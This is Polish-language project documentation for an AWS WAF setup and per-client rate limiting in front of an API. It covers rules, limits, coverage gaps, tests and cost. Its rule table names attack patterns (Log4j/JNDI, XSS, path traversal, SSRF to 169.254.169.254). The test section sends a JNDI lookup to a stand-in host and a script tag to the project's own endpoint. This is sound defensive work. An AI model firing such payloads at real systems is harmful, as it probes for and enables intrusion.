# Zapora aplikacyjna (AWS WAF) i limity zapytań

[English version](waf_en.md) · Decyzja: [ADR 0017](../adr/0017-rate-limits-at-the-edge-and-per-client.md) ·
Komendy: [commands.md, Web firewall](../commands.md#web-firewall)

## Spis treści

- [Czym jest WAF](#czym-jest-waf)
- [Gdzie stoi w tym projekcie](#gdzie-stoi-w-tym-projekcie)
- [Przez co przechodzi zapytanie](#przez-co-przechodzi-zapytanie)
- [Reguły po kolei](#reguły-po-kolei)
- [Drugi limit: na klienta w API](#drugi-limit-na-klienta-w-api)
- [Przed czym chroni](#przed-czym-chroni)
- [Przed czym nie chroni](#przed-czym-nie-chroni)
- [Jak to przetestować](#jak-to-przetestować)
- [Jak zobaczyć, co zablokował](#jak-zobaczyć-co-zablokował)
- [Zmiana limitów](#zmiana-limitów)
- [Koszt](#koszt)

## Czym jest WAF

WAF (web application firewall, zapora aplikacji webowych) ogląda każde zapytanie HTTP **zanim**
dotrze ono do aplikacji i na podstawie reguł decyduje, czy je przepuścić. Zwykła zapora
sieciowa (tutaj: security groupy) widzi tylko adresy i porty: "czy 203.0.113.7 może rozmawiać
z portem 443?". WAF widzi samo zapytanie: ścieżkę, parametry, nagłówki, treść oraz to, ile
zapytań ten sam adres wysłał w ostatnim czasie. Dzięki temu zatrzyma rzeczy, których zapora
sieciowa nie zauważy, np. nagłówek z ciągiem ataku na Log4j albo jeden adres wysyłający
tysiące zapytań na minutę.

AWS WAF to WAF zarządzany przez AWS. Jego konfiguracja to **web ACL** (web access control list,
lista kontroli dostępu): uporządkowana lista reguł plus akcja domyślna. Każda reguła ma warunek
i akcję (przepuść, zablokuj, policz). Pierwsza reguła, która pasuje i blokuje, kończy
sprawdzanie; jeśli żadna nie zablokuje, działa akcja domyślna (tutaj: przepuść). Web ACL jest
podpięty do zasobu, u nas do Application Load Balancera, i AWS wykonuje go wewnątrz load
balancera: nie ma dodatkowego serwera, niczego nie trzeba łatać i nie dochodzi żaden przeskok
w sieci.

## Gdzie stoi w tym projekcie

```
sklep / klient ──HTTPS──> Application Load Balancer ──HTTP 8080──> API na EC2
                          │ security group: 443 tylko z API_ALLOWED_CIDR
                          │ TLS 1.2/1.3 (certyfikat ACM)
                          └ AWS WAF web ACL  realtime-dynamic-pricing-<env>-api
```

Web ACL jest zdefiniowany w `infra/stack.yaml` (`ApiWebAcl`, podpięty przez
`ApiWebAclAssociation`) i powstaje oraz znika razem ze stackiem środowiska, jak wszystko inne
w nim.

## Przez co przechodzi zapytanie

W tej kolejności; pierwsze "nie" kończy sprawę:

1. **Security group load balancera**: czy adres źródłowy jest w `API_ALLOWED_CIDR`? Jeśli nie,
   połączenie nawet nie zostaje przyjęte (klient widzi timeout).
2. **TLS**: TLS 1.2 albo 1.3 z certyfikatem ACM. Starsze wersje są odrzucane.
3. **AWS WAF**, reguła po regule (następna sekcja). Blokada kończy się tutaj kodem `403`
   (reguły ataków) albo `429` (limit zapytań). API w ogóle nie widzi takiego zapytania.
4. **API**: Spring Security sprawdza token (brak albo zły: `401`; zły scope: `403`), potem
   limit na klienta (`429`), potem walidację (`400`), a dopiero potem wykonuje pracę.

Ponieważ WAF odpowiada przed API, `403` **bez** tokena to znak, że zablokowała je zapora; samo
API odpowiedziałoby `401`.

## Reguły po kolei

| Priorytet | Reguła | Co sprawdza | Akcja |
|---|---|---|---|
| 0 | `rate-limit-per-ip` | Ile zapytań ten sam adres źródłowy wysłał w ostatnich 5 minutach | Powyżej 3000: `429`, nagłówek `Retry-After: 60`, treść JSON |
| 1 | `aws-ip-reputation` (zarządzana przez AWS `AWSManagedRulesAmazonIpReputationList`) | Czy adres jest na listach zagrożeń Amazona: botnety, skanery, adresy widziane w atakach i DDoS | `403` |
| 2 | `aws-known-bad-inputs` (zarządzana przez AWS `AWSManagedRulesKnownBadInputsRuleSet`) | Wzorce znanych exploitów: Log4j / JNDI (`${jndi:...}`) w nagłówkach, URI lub treści, ładunki deserializacji Javy, `Host: localhost`, `PROPFIND`, ścieżki znanych podatnych plików | `403` |
| 3 | `aws-common` (zarządzana przez AWS `AWSManagedRulesCommonRuleSet`) | Podstawy OWASP Top 10: cross-site scripting (`<script>` w parametrach, treści, cookie), path traversal i dołączanie plików lokalnych / zdalnych (`../`, `http://` w parametrach), SSRF do metadanych EC2 (`169.254.169.254`), zapytania bez nagłówka `User-Agent` albo ze znanym złym botem, za długie parametry, cookie i ścieżki, zakazane rozszerzenia plików (`.log`, `.ini`, `.bak` ...) | `403`, poza regułą rozmiaru treści opisaną niżej |
| domyślna | | Nic powyżej nie zablokowało | przepuść |

Uwagi:

- **Limit na adres.** AWS WAF liczy zapytania każdego adresu w przesuwanym oknie 5 minut i
  sprawdza ten licznik co kilka sekund, więc blokada zaczyna działać mniej więcej w ciągu pół
  minuty od przekroczenia limitu i znika sama, gdy liczba zapytań adresu w oknie spadnie
  poniżej 3000 (zwykle 5–10 minut po ustaniu zalewu). Liczy się prawdziwy adres TCP widziany
  przez load balancer, a nie nagłówek `X-Forwarded-For`, więc klient nie obejdzie limitu
  podrobionym nagłówkiem. 3000 na 5 minut to średnio 10 na sekundę: dużo więcej niż wysyła
  jeden sklep czy generator ruchu, dużo mniej niż atak.
- **Rozmiar treści tylko liczony.** Zestaw common blokuje treść większą niż 8 KB. Pełna paczka
  zdarzeń (do 500 zdarzeń) jest większa, więc ta jedna reguła (`SizeRestrictions_BODY`) tylko
  liczy trafienia zamiast blokować. Rozmiar paczki ogranicza samo API (maksymalnie 500
  zdarzeń, inaczej `400`).
- **Zarządzane grupy reguł** pisze i aktualizuje AWS. Gdy pojawia się nowy exploit (jak Log4j
  w grudniu 2021), AWS dodaje regułę do grupy, a nasz web ACL używa jej bez żadnego deployu.

## Drugi limit: na klienta w API

WAF liczy na **adres**. Kilka sklepów za jednym firmowym proxy dzieli jeden adres, a jeden
klient może rozłożyć zapytania na wiele adresów, dlatego API ma własny limit na **klienta**,
liczony po polu `client_id` z tokena dostępowego:

- każdy klient aplikacji ma "wiadro" na 100 zapytań (burst), uzupełniane w tempie 600 na
  minutę (`app.rate-limit` w `api/src/main/resources/application.yml`);
- puste wiadro odpowiada `429` z `Retry-After` (za ile sekund zmieści się kolejne zapytanie)
  i treścią JSON w formacie problem; API zapisuje w logu `Rate limit exceeded clientId=...` raz
  na minutę na klienta;
- zapytania bez ważnego tokena są odrzucane kodem `401` przed limitem, więc nigdy nie zużywają
  wiadra prawdziwego klienta;
- generator ruchu respektuje `Retry-After`: czeka i wysyła tę samą paczkę jeszcze raz.

Liczniki są w pamięci API. Przy jednej instancji to jest dokładne; przy kilku instancjach za
load balancerem każda liczyłaby osobno (wtedy trzeba przenieść wiadra do Redisa albo
DynamoDB).

## Przed czym chroni

| Zagrożenie | Co zatrzymuje | Co się dzieje |
|---|---|---|
| Jeden adres zalewa API (skrypt, zepsuty klient, mały DoS) | WAF `rate-limit-per-ip` | `429` na brzegu po 3000 zapytań w 5 minut; API i instancja EC2 nie są obciążone |
| Klient z ważnym tokenem woła dużo za często (błąd, wyciek danych logowania) | limit na klienta w API | `429` po wyczerpaniu wiadra; inni klienci działają normalnie |
| Zapytania ze znanych złych adresów (botnety, skanery) | `aws-ip-reputation` | `403`, zanim zapytanie dotrze do API |
| Log4Shell i podobne znane exploity | `aws-known-bad-inputs` | `403`; ma sens, choć to API nie używa Log4j 2, bo skaner, który tego szuka, zostaje zatrzymany wcześnie |
| XSS, path traversal, dołączanie plików, SSRF do metadanych EC2 | `aws-common` | `403`; druga warstwa nad walidacją w API i IMDSv2 |
| Proste boty bez User-Agent, za długie parametry i nagłówki | `aws-common` | `403` |
| Ataki na poziomie sieci (SYN flood, odbicia UDP) | AWS Shield Standard, włączony domyślnie i darmowy na każdym load balancerze | AWS pochłania je przed load balancerem |

## Przed czym nie chroni

Znajomość ograniczeń jest równie ważna jak funkcje:

- **Rozproszony atak poniżej limitu.** 1000 adresów, z których każdy wysyła 2000 zapytań na 5
  minut, przejdzie przez regułę limitu. W tym projekcie security group wpuszcza tylko
  `API_ALLOWED_CIDR`, więc atakujący musiałby mieć adresy w zakresie sklepu. Przy całkowicie
  otwartym API dochodzi AWS Shield Advanced albo niższy limit na kosztowne ścieżki.
- **Skradzione ważne dane logowania.** WAF nie wie, do kogo należy token. Tym zajmuje się
  Cognito, krótki czas życia tokena (1 godzina), scope'y i limit na klienta.
- **Sztuczny popyt z normalnie wyglądających zapytań.** Bot, który 200 razy ogląda produkt z
  ważnym tokenem, wysyła zupełnie zwyczajne zapytania. To zadanie kroku 22: deduplikacja
  sesji, blokada podwyżek bez zamówień i alarmy popytu.
- **Błędy w naszym własnym kodzie.** WAF dopasowuje wzorce, nie rozumie logiki biznesowej.
  Walidacja w API, testy i sonda bezpieczeństwa dalej są potrzebne.
- **Wszystko za load balancerem.** Lambda sondy woła instancję bezpośrednio wewnątrz VPC;
  Lambdy czytają Kinesis i DynamoDB. Nic z tego nie przechodzi przez WAF i nic z tego nie jest
  dostępne z internetu.

## Jak to przetestować

Wszystko z katalogu głównego repozytorium, przy wdrożonym środowisku.

1. **Czy jest podpięty?** `./scripts/check-tls.sh np`, sprawdzenie 6 wypisuje nazwę web ACL i
   limit:

   ```
   OK    web ACL realtime-dynamic-pricing-np-api attached, at most 3000 requests per address in 5 minutes
   ```

2. **Czy działają reguły zarządzane i limit na klienta?** `./scripts/check-rate-limits.sh np`
   - trzy niegroźne zapytania wyglądające jak atak muszą dostać `403` od zapory: znacznik
     `<script>` w parametrze, wyrażenie Log4j `${jndi:...}` w nagłówku i brak `User-Agent`;
     zwykłe zapytanie bez tokena musi dostać `401` (dotarło do API);
   - 300 szybkich zapytań z tokenem klienta `demo-ui`: co najmniej 100 dostaje `200`, reszta
     `429` z `Retry-After`, a po odczekaniu klient znów dostaje `200`.

   Przykładowy wynik na np (grudzień 2026): 123 × `200`, 177 × `429`, `200` po odczekaniu.

3. **Czy działa limit na adres?** `./scripts/check-rate-limits.sh np waf` dodatkowo wysyła 3200
   zapytań o health i czeka, aż zapora odpowie `429`. **To blokuje Twój własny adres na 5–10
   minut** (UI, generator ruchu, curl), więc uruchamiaj na końcu.

4. **Ręcznie**, po jednym zapytaniu:

   ```bash
   API_URL=$(aws cloudformation describe-stacks --stack-name realtime-dynamic-pricing-np \
     --query "Stacks[0].Outputs[?OutputKey=='ApiUrl'].OutputValue" --output text)
   curl -s -o /dev/null -w '%{http_code}\n' "$API_URL/products"                                   # 401: dotarło do API
   curl -s -o /dev/null -w '%{http_code}\n' "$API_URL/products?q=%3Cscript%3E"                     # 403: WAF, XSS
   curl -s -o /dev/null -w '%{http_code}\n' -H 'User-Agent:' "$API_URL/products"                  # 403: WAF, brak User-Agent
   curl -s -o /dev/null -w '%{http_code}\n' -H 'X-Api-Version: ${jndi:ldap://example.invalid/a}' "$API_URL/products"  # 403: WAF, Log4j
   ```

   Te zapytania są bezpieczne: niosą tylko wzorzec, a WAF odrzuca je przed API.

## Jak zobaczyć, co zablokował

- **Dashboard** `realtime-dynamic-pricing-<env>`: widżet "Web firewall: allowed and blocked
  requests" (wszystkie reguły i reguła limitu) oraz "API through the load balancer: requests
  and errors" (`4xx`, `5xx` liczone przez load balancer).
- **Konsola WAF** (region eu-west-2, Web ACLs, `realtime-dynamic-pricing-<env>-api`, Sampled
  requests): do 100 ostatnich zapytań na regułę z adresem, krajem, ścieżką, nagłówkami i
  regułą, która zadziałała. Przechowywane przez 3 godziny.
- **CLI**: [commands.md, Web firewall](../commands.md#web-firewall) pokazuje reguły, adresy
  blokowane w tej chwili przez regułę limitu, próbki zapytań i sumy z metryk.
- **Limit na klienta**: log API, `Rate limit exceeded clientId=...`.

Nie ma alarmu na blokady: dziesięć darmowych alarmów jest już zajętych, a blokada oznacza, że
zapora robi swoje. Pełne logowanie zapytań (logi WAF do S3 albo CloudWatch Logs) jest
wyłączone, żeby nie generować kosztów; próbki i metryki wystarczą przy tej skali.

## Zmiana limitów

- Na adres: parametr stacka `WafRequestsPerIpPer5Minutes` w `infra/stack.yaml` (domyślnie
  3000, minimum 100), potem `./scripts/deploy.sh <env>`. Działa w ciągu minuty, bez przerwy.
- Na klienta: `app.rate-limit.requests-per-minute` i `burst` w `application.yml`, potem deploy
  (API startuje z nowymi wartościami). `enabled: false` wyłącza limit.
- Zanim podniesiesz któryś limit dla sklepu, ustal z nim szczytowe tempo zapytań;
  [przewodnik integracji](../integration.md) mówi sklepom, żeby po `429` ponawiały po czasie z
  `Retry-After`.

## Koszt

AWS WAF nalicza opłaty za web ACL, za każdą regułę i za zapytania, godzinowo, dopóki stack
istnieje: około 5 USD miesięcznie za web ACL plus 1 USD miesięcznie za każdą z 4 reguł (trzy
użyte tu grupy zarządzane przez AWS nie mają dodatkowej subskrypcji), plus 0,60 USD za milion
zapytań. To około 0,012 USD na godzinę, gdy środowisko działa, i zero po destroy. Limit na
klienta w API nic nie kosztuje.
